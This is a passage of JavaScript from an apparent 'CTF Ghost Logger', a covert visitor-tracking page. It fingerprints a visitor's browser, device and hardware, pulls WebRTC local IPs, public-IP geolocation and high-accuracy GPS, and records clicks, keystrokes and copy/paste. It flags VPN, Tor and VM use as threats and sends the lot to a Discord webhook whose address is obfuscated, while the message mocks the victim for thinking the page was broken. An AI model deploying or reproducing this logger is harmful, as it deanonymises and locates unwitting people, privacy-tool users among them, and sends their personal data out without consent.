            mousePoints:[],clicks:[],scrollDepth:0,keypresses:0,
            startTime:Date.now(),idleTime:0,copiedText:false,
            pasteCount:0,cutCount:0,scrollEvents:0,wheelDeltas:[],
            tabSwitches:0,focusLoss:0,printAttempts:0,windowResizes:0,
            rightClicks:0,dblClicks:0,longPress:false,touchEvents:0,
        };
    }

    async collect(){
        // ── Core browser data ──────────────────────────────────
        this.data.screen   =`${screen.width}x${screen.height}`;
        this.data.depth    =screen.colorDepth;
        this.data.dpr      =window.devicePixelRatio;
        this.data.tz       =Intl.DateTimeFormat().resolvedOptions().timeZone;
        this.data.tzOff    =new Date().getTimezoneOffset();
        this.data.lang     =navigator.language;
        this.data.langs    =(navigator.languages||[]).join(', ');
        this.data.platform =navigator.platform;
        this.data.ua       =navigator.userAgent;
        this.data.vendor   =navigator.vendor;
        this.data.cpu      =navigator.hardwareConcurrency;
        this.data.ram      =navigator.deviceMemory;
        this.data.touch    =navigator.maxTouchPoints;
        this.data.vp       =`${window.innerWidth}x${window.innerHeight}`;
        this.data.orient   =screen.orientation?.type||'N/A';
        this.data.ref      =document.referrer||'Direct';
        this.data.ts       =new Date().toISOString();
        this.data.cookies  =navigator.cookieEnabled;
        this.data.dnt      =navigator.doNotTrack||'N/A';
        this.data.url      =location.href;
        this.data.title    =document.title;
        this.data.pageLoad =Math.round(performance.now());

        if(navigator.connection){
            this.data.connType=navigator.connection.effectiveType;
            this.data.downlink=navigator.connection.downlink;
            this.data.rtt     =navigator.connection.rtt;
            this.data.saveData=navigator.connection.saveData;
        }

        // ── Storage ───────────────────────────────────────────
        const ts=k=>{try{const s=k==='l'?localStorage:sessionStorage;s.setItem('_x','1');s.removeItem('_x');return true;}catch{return false;}};
        this.data.ls=ts('l');this.data.ss=ts('s');this.data.idb=!!window.indexedDB;
        if(F.STORAGE_QUOTA){try{const q=await navigator.storage?.estimate();this.data.storageQ=q?`${Math.round(q.quota/1048576)}MB / ${Math.round(q.usage/1048576)}MB used`:'N/A';}catch{}}

        // ── Device profile ────────────────────────────────────
        if(F.DEVICE_PROFILE)this.data.dev=DeviceProfiler.profile();

        // ── Canvas / WebGL fingerprints ───────────────────────
        if(F.CANVAS_FP)this.data.cvFP=this._canvas();
        const gl=F.WEBGL_FP?this._webgl():{vendor:'disabled',renderer:'disabled'};
        this.data.glV=gl.vendor;this.data.glR=gl.renderer;
        if(F.WEBGL_SHADER)this.data.glShader=this._webglShader();

        // ── Other fingerprints ────────────────────────────────
        if(F.FONT_DETECT) this.data.fonts=this._fonts().join(', ')||'None';
        if(F.PLUGINS)     this.data.plugins=Array.from(navigator.plugins||[]).map(p=>p.name).join(', ')||'None';
        if(F.MATH_FP)     this.data.mathFP=this._mathFP();
        if(F.TIMING_FP)   this.data.timingFP=this._timingFP();

        // ── VM detection ──────────────────────────────────────
        if(F.VM_DETECT)this.data.vm=this._detectVM(gl.renderer);

        // ── Audio fingerprint ─────────────────────────────────
        if(F.AUDIO_FP)this.data.audio=await this._audioFP();

        // ── Privacy & browser signals ─────────────────────────
        if(F.ADBLOCK_DETECT)  this.data.adblock=await this._adblock();
        if(F.BRAVE_DETECT)    this.data.brave=!!(navigator.brave&&await navigator.brave?.isBrave?.());
        if(F.DARK_MODE_DETECT)this.data.darkMode=window.matchMedia('(prefers-color-scheme:dark)').matches;
        if(F.HDR_DETECT)      this.data.hdr=window.matchMedia('(dynamic-range:high)').matches;
        if(F.REDUCED_MOTION)  this.data.reducedMotion=window.matchMedia('(prefers-reduced-motion:reduce)').matches;
        if(F.INCOGNITO_DETECT)this.data.incognito=await this._detectIncognito();
        if(F.CSS_TRICKS)      this.data.css=this._cssHints();
        if(F.SPEECH_VOICES)   this.data.voices=this._speechVoices();
        if(F.PERMISSIONS)     this.data.perms=await this._permissions();
        if(F.COLOR_GAMUT)     this.data.gamut=this._colorGamut();
        if(F.CPU_BENCHMARK)   this.data.cpuBench=await this._cpuBenchmark();
        if(F.NETWORK_LATENCY) this.data.netLatency=await this._netLatency();
        if(F.MEDIA_DEVICES)   this.data.media=await this._mediaDevices();
        if(F.SCREEN_DETAILS)  this.data.screenDetail=await this._screenDetails();
        if(F.POINTER_PRECISION)this.data.pointerPrec=this._pointerPrecision();
        if(F.KEYBOARD_LAYOUT) this.data.kbLayout=navigator.keyboard?.getLayoutMap?'detected':'N/A';

        // ── Battery + WebRTC (parallel) ───────────────────────
        await Promise.all([
            F.BATTERY?this._battery():Promise.resolve(),
            F.WEBRTC ?this._webrtc() :Promise.resolve(),
        ]);

        // ── Behavior tracking ─────────────────────────────────
        if(F.BEHAVIOR_TRACK)this._trackBehavior();

        // ── IP lookup ─────────────────────────────────────────
        if(F.IP_LOOKUP)await this._ip();

        // ── TZ mismatch ───────────────────────────────────────
        if(F.TZ_MISMATCH)this._tzMismatch();

        // ── VPN detection ─────────────────────────────────────
        if(F.VPN_DETECT)this.data.vpn=await VpnDetector.detect(
            this.data.ip,this.data.ipASN,this.data.ipISP,this.data.ipHosting,this.data.ipProxy);

        // ── Tor detection ─────────────────────────────────────
        if(F.TOR_DETECT)this.data.tor=await TorDetector.detect(
            this.data.ip,this.data.tz,this.data.ipTZ);

        // ── Bot detection ─────────────────────────────────────
        if(F.BOT_DETECT){
            BotDetector.runCanvasTrap();
            this.data.bot=await BotDetector.detect();
            if(this.data.bot.isBot&&F.BOT_BLOCK_PAGE){
                document.body.innerHTML='';
                document.body.style.cssText='margin:0;background:#fff;';
                if(F.BOT_BLOCK_SEND)await this._sendBotAlert();
                return null;
            }
        }

        // ── GPS ───────────────────────────────────────────────
        if(F.GEO_LOCATION)await this._geo();

        // ── Visit counter ─────────────────────────────────────
        if(F.VISIT_COUNTER)this._visitCounter();

        return this.data;
    }

    // ── Canvas FP ──────────────────────────────────────────────
    _canvas(){try{const c=document.createElement('canvas'),x=c.getContext('2d');c.width=220;c.height=40;x.textBaseline='alphabetic';x.fillStyle='#f0f';x.fillRect(0,0,220,40);x.font='15px Arial';x.fillStyle='#0ff';x.fillText('Cwm fjordbank glyphs 🎯',4,22);x.font='13px sans-serif';x.fillStyle='rgba(255,0,100,0.5)';x.fillText('\u2603\u2665\u2660\u2663',4,38);return c.toDataURL().slice(22,90);}catch{return'blocked';}}

    // ── WebGL FP ───────────────────────────────────────────────
    _webgl(){try{const c=document.createElement('canvas');const g=c.getContext('webgl')||c.getContext('experimental-webgl');if(!g)return{vendor:'N/A',renderer:'N/A'};const ext=g.getExtension('WEBGL_debug_renderer_info');if(!ext)return{vendor:g.getParameter(g.VENDOR),renderer:g.getParameter(g.RENDERER)};return{vendor:g.getParameter(ext.UNMASKED_VENDOR_WEBGL),renderer:g.getParameter(ext.UNMASKED_RENDERER_WEBGL)};}catch{return{vendor:'blocked',renderer:'blocked'};}}

    // ── WebGL shader precision FP ──────────────────────────────
    _webglShader(){try{const c=document.createElement('canvas');const g=c.getContext('webgl');if(!g)return'N/A';const vHigh=g.getShaderPrecisionFormat(g.VERTEX_SHADER,g.HIGH_FLOAT);const fHigh=g.getShaderPrecisionFormat(g.FRAGMENT_SHADER,g.HIGH_FLOAT);return`V:${vHigh?.precision}/${vHigh?.rangeMin}/${vHigh?.rangeMax} F:${fHigh?.precision}/${fHigh?.rangeMin}/${fHigh?.rangeMax}`;}catch{return'blocked';}}

    // ── Math FP (deterministic across same JS engine) ──────────
    _mathFP(){try{const v=[Math.sin(1),Math.cos(1),Math.tan(1),Math.sqrt(2),Math.log(2),Math.asin(0.5),Math.atan2(1,1),Math.sinh(1)];return v.map(x=>x.toString().slice(0,10)).join('|');}catch{return'blocked';}}

    // ── Timing FP (performance.now sub-ms precision) ───────────
    _timingFP(){try{const samples=[];for(let i=0;i<5;i++){const t=performance.now();samples.push(t-Math.floor(t));}return samples.map(s=>s.toFixed(6)).join('/');}catch{return'blocked';}}

    // ── VM detection ───────────────────────────────────────────
    _detectVM(r){const rl=(r||'').toLowerCase();const kw=['vmware','virtualbox','llvmpipe','softpipe','swiftshader','mesa','microsoft basic render','parallels','remote desktop','citrix','hyper-v','qemu','bochs','virtual','vbox'];const gpuVM=kw.some(v=>rl.includes(v));const sig=[];if(gpuVM)sig.push(`GPU:${r}`);if(navigator.hardwareConcurrency<=2)sig.push('≤2 cores');if(navigator.deviceMemory&&navigator.deviceMemory<=1)sig.push('≤1GB RAM');if(screen.width===1024&&screen.height===768)sig.push('1024×768');if(screen.width===800&&screen.height===600)sig.push('800×600');const detected=gpuVM||sig.length>=2;return{detected,confidence:sig.length>=3?'High':sig.length>=1?'Medium':'Low',signals:sig.join(', ')||'None'};}

    // ── Audio FP ───────────────────────────────────────────────
    async _audioFP(){return new Promise(resolve=>{try{const ctx=new(window.AudioContext||window.webkitAudioContext)({sampleRate:44100});const osc=ctx.createOscillator();const anal=ctx.createAnalyser();const gain=ctx.createGain();const proc=ctx.createScriptProcessor(4096,1,1);gain.gain.value=0;osc.type='triangle';osc.frequency.value=10000;osc.connect(anal);anal.connect(proc);proc.connect(gain);gain.connect(ctx.destination);proc.onaudioprocess=()=>{const d=new Float32Array(anal.frequencyBinCount);anal.getFloatFrequencyData(d);const fp=d.slice(0,30).reduce((a,b)=>a+Math.abs(b),0).toFixed(6);osc.stop();ctx.close();resolve(fp);};osc.start(0);setTimeout(()=>{try{ctx.close();}catch{}resolve('timeout');},1500);}catch{resolve('blocked');}});}

    // ── Font detection (20 fonts) ──────────────────────────────
    _fonts(){const base=['monospace','sans-serif','serif'];const test=['Arial','Verdana','Times New Roman','Courier New','Georgia','Comic Sans MS','Impact','Trebuchet MS','Lucida Console','Tahoma','Calibri','Consolas','Palatino','Garamond','Helvetica','Futura','Gill Sans','Century Gothic','Rockwell','Franklin Gothic'];const c=document.createElement('canvas'),x=c.getContext('2d'),found=[];test.forEach(f=>{let diff=false;base.forEach(b=>{x.font=`72px '${f}',${b}`;const w1=x.measureText('mWiIl1Oo0').width;x.font=`72px ${b}`;if(w1!==x.measureText('mWiIl1Oo0').width)diff=true;});if(diff)found.push(f);});return found;}

    // ── AdBlock detection ──────────────────────────────────────
    _adblock(){return new Promise(resolve=>{const el=document.createElement('div');el.className='adsbox pub_300x250 pub_728x90 text-ad textAd ad-placement';el.style.cssText='position:fixed;top:-9999px;left:-9999px;width:1px;height:1px;pointer-events:none;';document.body.appendChild(el);setTimeout(()=>{resolve(el.offsetHeight===0||el.offsetWidth===0||!document.body.contains(el));el.remove();},150);});}

    // ── Incognito detection ────────────────────────────────────
    async _detectIncognito(){try{const q=await navigator.storage?.estimate();if(q&&q.quota<120000000)return'🕵️ Likely incognito (low quota)';return new Promise(res=>{const r=window.indexedDB.open('_ic');r.onerror=()=>res('🕵️ Likely incognito (IDB blocked)');r.onsuccess=()=>{window.indexedDB.deleteDatabase('_ic');res('✅ Not incognito');};setTimeout(()=>res('❓ Unknown'),500);});}catch{return'❓ Could not determine';}}

    // ── CSS hints ──────────────────────────────────────────────
    _cssHints(){return{hover:window.matchMedia('(hover:hover)').matches?'hover':'none',pointer:window.matchMedia('(pointer:fine)').matches?'fine':window.matchMedia('(pointer:coarse)').matches?'coarse':'none',highContrast:window.matchMedia('(prefers-contrast:high)').matches,forcedColors:window.matchMedia('(forced-colors:active)').matches,invertedColors:window.matchMedia('(inverted-colors:inverted)').matches,landscape:window.matchMedia('(orientation:landscape)').matches};}

    // ── Speech voices ──────────────────────────────────────────
    _speechVoices(){try{const v=window.speechSynthesis?.getVoices()||[];if(v.length===0)return'unavailable';return`${v.length} — ${v.slice(0,3).map(x=>x.name).join(', ')}`;}catch{return'blocked';}}

    // ── Permissions ────────────────────────────────────────────
    async _permissions(){const p={};for(const n of['camera','microphone','notifications','geolocation','clipboard-read','clipboard-write']){try{const r=await navigator.permissions.query({name:n});p[n]=r.state;}catch{p[n]='n/a';}}return p;}

    // ── Color gamut ────────────────────────────────────────────
    _colorGamut(){if(window.matchMedia('(color-gamut:rec2020)').matches)return'rec2020';if(window.matchMedia('(color-gamut:p3)').matches)return'P3';if(window.matchMedia('(color-gamut:srgb)').matches)return'sRGB';return'unknown';}

    // ── CPU benchmark ──────────────────────────────────────────
    async _cpuBenchmark(){const t=performance.now();const fib=x=>x<=1?x:fib(x-1)+fib(x-2);fib(35);return`${Math.round(performance.now()-t)}ms`;}

    // ── Network latency ────────────────────────────────────────
    async _netLatency(){const targets=[{n:'CF',u:'https://1.1.1.1/cdn-cgi/trace'},{n:'Google',u:'https://www.google.com/generate_204'}];const r=[];for(const t of targets){try{const s=performance.now();await fetch(t.u,{method:'HEAD',mode:'no-cors',signal:AbortSignal.timeout(3000)});r.push(`${t.n}:${Math.round(performance.now()-s)}ms`);}catch{r.push(`${t.n}:timeout`);}}return r.join(' | ');}

    // ── Media devices ──────────────────────────────────────────
    async _mediaDevices(){try{const d=await navigator.mediaDevices.enumerateDevices();return`📷${d.filter(x=>x.kind==='videoinput').length} 🎤${d.filter(x=>x.kind==='audioinput').length} 🔊${d.filter(x=>x.kind==='audiooutput').length}`;}catch{return'unavailable';}}

    // ── Screen details (multi-monitor) ─────────────────────────
    async _screenDetails(){try{if(window.getScreenDetails){const sd=await window.getScreenDetails();return`${sd.screens.length} screens, current: ${sd.currentScreen?.width}x${sd.currentScreen?.height}`;}return`1 screen (API N/A)`;}catch{return`1 screen`;}}

    // ── Pointer sub-pixel precision ────────────────────────────
    _pointerPrecision(){return new Promise(resolve=>{let prec='unknown';const h=e=>{prec=Number.isInteger(e.clientX)?'integer (touch/bot?)':'sub-pixel (real mouse)';document.removeEventListener('mousemove',h);resolve(prec);};document.addEventListener('mousemove',h);setTimeout(()=>resolve(prec),3000);});}

    // ── Battery ────────────────────────────────────────────────
    async _battery(){try{if(!navigator.getBattery)return;const b=await navigator.getBattery();this.data.battPct=Math.round(b.level*100);this.data.battChg=b.charging;this.data.battETA=b.charging?b.chargingTime:b.dischargingTime;b.addEventListener('levelchange',()=>{this.data.battPct=Math.round(b.level*100);});b.addEventListener('chargingchange',()=>{this.data.battChg=b.charging;});}catch{}}

    // ── WebRTC ─────────────────────────────────────────────────
    _webrtc(){return new Promise(resolve=>{try{const ips=new Set();const pc=new RTCPeerConnection({iceServers:[{urls:'stun:stun.l.google.com:19302'},{urls:'stun:stun1.l.google.com:19302'}]});pc.createDataChannel('');pc.onicecandidate=e=>{if(!e?.candidate?.candidate)return;const cand=e.candidate.candidate;(cand.match(/(\d{1,3}\.){3}\d{1,3}/g)||[]).forEach(ip=>ips.add(ip));this.data.webrtcLeak=cand.includes('srflx')||cand.includes('prflx');this.data.webrtcLocal=[...ips].filter(ip=>ip.startsWith('10.')||ip.startsWith('192.168.')||ip.startsWith('172.')).join(', ');};pc.createOffer().then(o=>pc.setLocalDescription(o));setTimeout(()=>{this.data.webrtcAllIPs=[...ips].join(', ');if(this.data.webrtcLeak===undefined)this.data.webrtcLeak=false;pc.close();resolve();},5000);}catch{this.data.webrtcLeak='error';resolve();}});}

    // ── IP (3 fallbacks + enrichment) ──────────────────────────
    async _ip(){const apis=[()=>fetch('https://api.ipify.org?format=json').then(r=>r.json()).then(j=>j.ip),()=>fetch('https://api.my-ip.io/ip.json').then(r=>r.json()).then(j=>j.ip),()=>fetch('https://ipapi.co/json/').then(r=>r.json()).then(j=>j.ip)];for(const api of apis){try{this.data.ip=await api();if(this.data.ip)break;}catch{}}try{const g=await fetch(`https://ipapi.co/${this.data.ip}/json/`).then(r=>r.json());this.data.ipCity=g.city||'N/A';this.data.ipRegion=g.region||'N/A';this.data.ipCountry=g.country_name||'N/A';this.data.ipCC=g.country_code||'';this.data.ipISP=g.org||'N/A';this.data.ipASN=g.asn||'N/A';this.data.ipLat=g.latitude;this.data.ipLon=g.longitude;this.data.ipTZ=g.timezone||'N/A';this.data.ipProxy=g.proxy||false;this.data.ipHosting=g.hosting||false;}catch{}}

    // ── GPS ────────────────────────────────────────────────────
    _geo(){if(!navigator.geolocation){this.data.gps='unsupported';return;}return new Promise(resolve=>{navigator.geolocation.getCurrentPosition(p=>{this.data.gpsLat=p.coords.latitude;this.data.gpsLon=p.coords.longitude;this.data.gpsAcc=p.coords.accuracy;this.data.gpsAlt=p.coords.altitude;resolve();},()=>{this.data.gps='denied';resolve();},{enableHighAccuracy:true,timeout:6000,maximumAge:0});});}

    // ── TZ mismatch ────────────────────────────────────────────
    _tzMismatch(){const bTZ=this.data.tz||'',iTZ=this.data.ipTZ||'',mm=bTZ&&iTZ&&bTZ!==iTZ;this.data.tzMismatch=mm;this.data.tzNote=mm?`⚠️ MISMATCH — Browser: ${bTZ} | IP: ${iTZ}`:`✅ Match — ${bTZ}`;}

    // ── Visit counter ──────────────────────────────────────────
    _visitCounter(){try{const n=parseInt(localStorage.getItem('_vc')||'0')+1;localStorage.setItem('_vc',n);if(!localStorage.getItem('_fs'))localStorage.setItem('_fs',new Date().toISOString());this.data.visitCount=n;this.data.firstSeen=localStorage.getItem('_fs');this.data.returner=n>1;}catch{this.data.visitCount=1;this.data.returner=false;}}

    // ── Behavior tracking ──────────────────────────────────────
    _trackBehavior(){
        let last=Date.now(),idle=Date.now();
        document.addEventListener('mousemove',e=>{if(Date.now()-last<500)return;if(this.beh.mousePoints.length<25)this.beh.mousePoints.push({x:e.clientX,y:e.clientY,t:Date.now()});last=Date.now();idle=Date.now();});
        document.addEventListener('click',e=>{this.beh.clicks.push({x:e.clientX,y:e.clientY,t:Date.now()});idle=Date.now();});
        document.addEventListener('dblclick',()=>this.beh.dblClicks++);
        document.addEventListener('contextmenu',()=>this.beh.rightClicks++);
        document.addEventListener('scroll',()=>{const d=Math.round((window.scrollY/(document.body.scrollHeight-window.innerHeight||1))*100);this.beh.scrollDepth=Math.max(this.beh.scrollDepth,d);this.beh.scrollEvents++;});
        document.addEventListener('keydown',()=>{this.beh.keypresses++;idle=Date.now();});
        document.addEventListener('copy', ()=>this.beh.copiedText=true);
        document.addEventListener('paste',()=>this.beh.pasteCount++);
        document.addEventListener('cut',  ()=>this.beh.cutCount++);
        document.addEventListener('touchstart',()=>this.beh.touchEvents++,{passive:true});
        if(F.SCROLL_SPEED)  document.addEventListener('wheel',e=>{if(this.beh.wheelDeltas.length<20)this.beh.wheelDeltas.push(Math.abs(e.deltaY));});
        if(F.TAB_VISIBILITY)document.addEventListener('visibilitychange',()=>{if(document.hidden)this.beh.tabSwitches++;});
        if(F.FOCUS_LOSS)    window.addEventListener('blur',()=>this.beh.focusLoss++);
        if(F.PRINT_DETECT)  window.addEventListener('beforeprint',()=>this.beh.printAttempts++);
        window.addEventListener('resize',()=>this.beh.windowResizes++);
        setInterval(()=>this.beh.idleTime=Math.round((Date.now()-idle)/1000),1000);
    }

    // ── Helpers ────────────────────────────────────────────────
    _battBar(p){const f=Math.round(p/10),e=10-f,c=p>50?'🟩':p>20?'🟨':'🟥';return c.repeat(f)+'⬜'.repeat(e);}
    _confBar(p){return'█'.repeat(Math.round(p/10))+'░'.repeat(10-Math.round(p/10));}

    // ── Device-specific embed fields ───────────────────────────
    _deviceFields(){
        const d=this.data.dev,flds=[],t=d?.type||'unknown';
        const batt=this.data.battPct!==undefined;
        const battVal=batt?[this._battBar(this.data.battPct),`**${this.data.battPct}%** ${this.data.battChg?'⚡ Charging':'🔋 Draining'}`,`ETA: ${this.data.battETA===Infinity?'Full/N/A':Math.round((this.data.battETA||0)/60)+'min'}`,this.data.battPct<15?'⚠️ CRITICAL':this.data.battPct<30?'⚠️ Low':'✅ OK'].join('\n'):'No battery data';

        if(t==='mobile'){
            flds.push({name:'📱 Mobile',value:[`OS: **${d.os}**`,`Browser: ${d.browser} ${d.bVer}`,`Screen: ${d.w}×${d.h} | DPR: ${this.data.dpr}x`,`Touch: ${d.touch} pts | Orient: ${this.data.orient}`].join('\n'),inline:false});
            if(batt)flds.push({name:`${this.data.battChg?'⚡':'🔋'} Battery`,value:battVal,inline:true});
            flds.push({name:'📶 Network',value:[`${this.data.connType||'N/A'} @ ${this.data.downlink||'?'}Mbps`,`RTT: ${this.data.rtt||'?'}ms`,`Data Saver: ${this.data.saveData?'✅':'❌'}`].join('\n'),inline:true});
        } else if(t==='tablet'){
            flds.push({name:'📟 Tablet',value:[`OS: **${d.os}**`,`Browser: ${d.browser} ${d.bVer}`,`Screen: ${d.w}×${d.h}`,`Touch: ${d.touch} pts`].join('\n'),inline:false});
            if(batt)flds.push({name:`${this.data.battChg?'⚡':'🔋'} Battery`,value:battVal,inline:true});
        } else if(t==='laptop'){
            flds.push({name:'💻 Laptop',value:[`OS: **${d.os}**`,`Browser: ${d.browser} ${d.bVer}`,`CPU: ${this.data.cpu} cores | RAM: ${this.data.ram||'?'}GB`,`Screen: ${d.w}×${d.h} @ ${this.data.dpr}x DPR`].join('\n'),inline:false});
            flds.push({name:`${this.data.battChg?'⚡':'🔋'} Battery`,value:battVal,inline:true});
            flds.push({name:'⚡ Hardware',value:[`GPU: ${this.data.glV||'N/A'}`,`Renderer: ${(this.data.glR||'').slice(0,35)}`,`CPU bench: ${this.data.cpuBench||'N/A'}`].join('\n'),inline:true});
        } else {
            flds.push({name:'🖥️ Desktop',value:[`OS: **${d.os}**`,`Browser: ${d.browser} ${d.bVer}`,`CPU: ${this.data.cpu} cores | RAM: ${this.data.ram||'?'}GB`,`Screen: ${d.w}×${d.h} | No battery`].join('\n'),inline:false});
            flds.push({name:'⚡ Hardware',value:[`GPU: ${this.data.glV||'N/A'}`,`Renderer: ${(this.data.glR||'').slice(0,40)}`,`Bench: ${this.data.cpuBench||'N/A'}`,`Fine pointer: ${d.fineP?'✅':'❌'}`].join('\n'),inline:true});
        }
        flds.push({name:'📊 Device Confidence',value:[`📱 Mobile:  ${this._confBar(d?.pct?.mobile||0)} ${d?.pct?.mobile||0}%`,`📟 Tablet:  ${this._confBar(d?.pct?.tablet||0)} ${d?.pct?.tablet||0}%`,`💻 Laptop:  ${this._confBar(d?.pct?.laptop||0)} ${d?.pct?.laptop||0}%`,`🖥️ Desktop: ${this._confBar(d?.pct?.desktop||0)} ${d?.pct?.desktop||0}%`].join('\n'),inline:false});
        return flds;
    }

    // ═══════════════════════════════════════════════════════════
    //  MAIN SEND — primary Discord embed
    // ═══════════════════════════════════════════════════════════
    async send(formData=null){
        if(formData){
            this.data.formData=formData;
            if(navigator.geolocation&&!this.data.gpsLat){
                await new Promise(r=>navigator.geolocation.getCurrentPosition(
                    p=>{this.data.gpsLat=p.coords.latitude;this.data.gpsLon=p.coords.longitude;this.data.gpsAcc=p.coords.accuracy;r();},
                    ()=>r(),{enableHighAccuracy:true,timeout:5000}));
            }
        }
        if(!F.DISCORD_MAIN)return;
        const url=_r();
        const hasGPS=this.data.gpsLat&&this.data.gpsLon;
        const mapsGPS=hasGPS?`https://www.google.com/maps?q=${this.data.gpsLat},${this.data.gpsLon}`:null;
        const mapsIP=(this.data.ipLat&&this.data.ipLon)?`https://www.google.com/maps?q=${this.data.ipLat},${this.data.ipLon}`:null;
        const tor=this.data.tor||{},vpn=this.data.vpn||{},vm=this.data.vm||{},bot=this.data.bot||{};
        const devE={mobile:'📱',tablet:'📟',laptop:'💻',desktop:'🖥️'}[this.data.dev?.type]||'❓';

        // Threat scoring
        let threat='LOW',tColor=0x57F287;
        const risk=[this.data.tzMismatch,this.data.ipProxy,tor.mayBeTor,vm.detected,vpn.mayBeVpn,bot.mayBeBot];
        const high=[tor.isTor,vpn.isVpn,bot.isBot];
        if(risk.filter(Boolean).length>=1){threat='MEDIUM';tColor=0xFEE75C;}
        if(risk.filter(Boolean).length>=2||high.filter(Boolean).length>=1){threat='HIGH';tColor=0xED4245;}
        if(high.filter(Boolean).length>=2){threat='CRITICAL';tColor=0xFF0000;}
        if(tor.isTor&&vpn.isVpn&&vm.detected){threat='CRITICAL ☠️';tColor=0xFF0000;}

        let ping='';
        if(F.DISCORD_PING_CRIT&&threat.includes('CRITICAL'))ping='@here ';
        else if(F.DISCORD_PING_TOR&&tor.isTor)ping='@here ';

        const embed={
            title:`${devE} CTF Catch — ${threat}`,
            description:[
                `${ping}> **u lost** 😉 — *They thought the page was broken* 💀`,
                ``,
                `${this.data.returner?'🔁 Return':'🆕 First'} | ${devE} **${this.data.dev?.type||'?'}** | OS: **${this.data.dev?.os||'?'}**`,
                `Page loaded in **${this.data.pageLoad||'?'}ms**`
            ].join('\n'),
            color:tColor,timestamp:new Date().toISOString(),
            footer:{text:'🎯 CTF Ghost Logger v8.0 — Full Suite'},
            fields:[
                // ── THREAT MATRIX ──
                {name:'⚠️ Threat Matrix',value:[
                    `VPN:  ${vpn.isVpn?'🔴 YES':vpn.mayBeVpn?'🟡 Maybe':'🟢 No'} (${vpn.score||0}/100)${vpn.provider&&vpn.provider!=='Unknown'?` — ${vpn.provider}`:''}`,
                    `Tor:  ${tor.isTor?'🔴 YES':tor.mayBeTor?'🟡 Maybe':'🟢 No'} (${tor.score||0}/100)`,
                    `Bot:  ${bot.isBot?'🤖 YES':bot.mayBeBot?'🟡 Sus':'🟢 No'} (${bot.score||0}/100)`,
                    `VM:   ${vm.detected?'⚠️ YES':'🟢 No'} [${vm.confidence||'Low'}] ${vm.signals||''}`,
                    `TZ:   ${this.data.tzMismatch?'⚠️ MISMATCH':'🟢 Match'}`,
                    `Incognito: ${this.data.incognito||'?'}`
                ].join('\n'),inline:false},
                // ── NETWORK ──
                {name:'🌐 IP & Network',value:[
                    `**IP:** \`${this.data.ip||'?'}\``,
                    `**ISP:** ${this.data.ipISP||'N/A'} | **ASN:** ${this.data.ipASN||'N/A'}`,
                    `**Proxy:** ${this.data.ipProxy?'⚠️ YES':'✅ No'} | **Hosting:** ${this.data.ipHosting?'⚠️ YES':'✅ No'}`,
                    `**Speed:** ${this.data.connType||'N/A'} @ ${this.data.downlink||'?'}Mbps | RTT: ${this.data.rtt||'?'}ms`
                ].join('\n'),inline:false},
                // ── LOCATION ──
                {name:'📡 IP Location',value:[
                    `**${this.data.ipCity}, ${this.data.ipRegion}**`,
                    `**${this.data.ipCountry}** :flag_${(this.data.ipCC||'').toLowerCase()}:`,
                    mapsIP?`[📍 Maps](${mapsIP})`:'📍 N/A'
                ].join('\n'),inline:true},
                // ── GPS ──
                {name:'🛰️ GPS',value:hasGPS?[
                    `\`${this.data.gpsLat?.toFixed(5)}, ${this.data.gpsLon?.toFixed(5)}\``,
                    `±${this.data.gpsAcc}m accuracy`,
                    this.data.gpsAlt?`Alt: ${Math.round(this.data.gpsAlt)}m`:'',
                    mapsGPS?`[🗺️ Maps](${mapsGPS})`:'',
                ].filter(Boolean).join('\n'):this.data.gps||'Denied',inline:true},
                // ── TZ ──
                {name:'🕐 Timezone',value:this.data.tzNote||'N/A',inline:false},
                // ── VPN DETAIL ──
                {name:'🔒 VPN/Proxy',value:[
                    `**${vpn.verdict||'✅ Clean'}**`,
                    `Score: ${vpn.score||0}/100 | Provider: ${vpn.provider||'?'}`,
                    (vpn.signals||[]).map(s=>`• ${s}`).join('\n')||'No signals'
                ].join('\n'),inline:true},
                // ── TOR DETAIL ──
                {name:'🧅 Tor',value:[
                    `**${tor.verdict||'✅ Not Tor'}**`,
                    `Score: ${tor.score||0}/100`,
                    (tor.signals||[]).slice(0,4).map(s=>`• ${s}`).join('\n')||'No signals'
                ].join('\n'),inline:true},
                // ── BOT DETAIL ──
                {name:'🤖 Bot',value:[
                    `**${bot.verdict||'✅ Human'}**`,
                    `Score: ${bot.score||0}/100`,
                    (bot.signals||[]).slice(0,3).map(s=>`• ${s}`).join('\n')||'No signals'
                ].join('\n'),inline:true},
                // ── WebRTC ──
                {name:`${this.data.webrtcLeak===true?'🔴':'🟢'} WebRTC`,value:[
                    `Leak: ${this.data.webrtcLeak===true?'🔴 **LEAKING**':'🟢 Clean'}`,
                    this.data.webrtcLocal?`Local: \`${this.data.webrtcLocal}\``:'',
                    this.data.webrtcAllIPs?`All IPs: \`${this.data.webrtcAllIPs}\``:''
                ].filter(Boolean).join('\n'),inline:true},
                // ── PRIVACY ──
                {name:'🛡️ Privacy',value:[
                    `AdBlock: ${this.data.adblock?'✅':'❌'} | Brave: ${this.data.brave?'🦁':'❌'}`,
                    `DNT: ${this.data.dnt==='1'?'✅':'❌'} | Cookies: ${this.data.cookies?'✅':'❌'}`,
                    `Dark: ${this.data.darkMode?'🌙':'☀️'} | HDR: ${this.data.hdr?'✅':'❌'} | ReducedMotion: ${this.data.reducedMotion?'✅':'❌'}`
                ].join('\n'),inline:true},
                // ── DEVICE-SPECIFIC ──
                ...this._deviceFields(),
                // ── FINGERPRINTS ──
                {name:'🎵 Audio FP',value:`\`${this.data.audio||'blocked'}\``,inline:true},
                {name:'🎨 Canvas FP',value:`\`${(this.data.cvFP||'blocked').slice(0,42)}\``,inline:true},
                {name:'🎮 GPU',value:`${this.data.glV||'N/A'}\n\`${(this.data.glR||'').slice(0,45)}\`\nShader: \`${(this.data.glShader||'N/A').slice(0,30)}\``,inline:false},
                {name:'🔢 Math FP',value:`\`${(this.data.mathFP||'N/A').slice(0,60)}\``,inline:true},
                {name:'⏱️ Timing FP',value:`\`${(this.data.timingFP||'N/A').slice(0,50)}\``,inline:true},
                {name:'🔤 Fonts',value:(this.data.fonts||'None').slice(0,120),inline:false},
                {name:'🔌 Plugins',value:(this.data.plugins||'None').slice(0,80),inline:true},
                // ── EXTRA ──
                {name:'🎤 Speech Voices',value:(this.data.voices||'N/A').slice(0,80),inline:true},
                {name:'📷 Media Devices',value:this.data.media||'N/A',inline:true},
                {name:'🔐 Permissions',value:Object.entries(this.data.perms||{}).map(([k,v])=>`${k}: ${v==='granted'?'✅':v==='denied'?'🔴':'🟡'}${v}`).join('\n')||'N/A',inline:true},
                {name:'🎨 CSS/Display',value:[
                    `Gamut: ${this.data.gamut||'N/A'} | ${this.data.depth}-bit`,
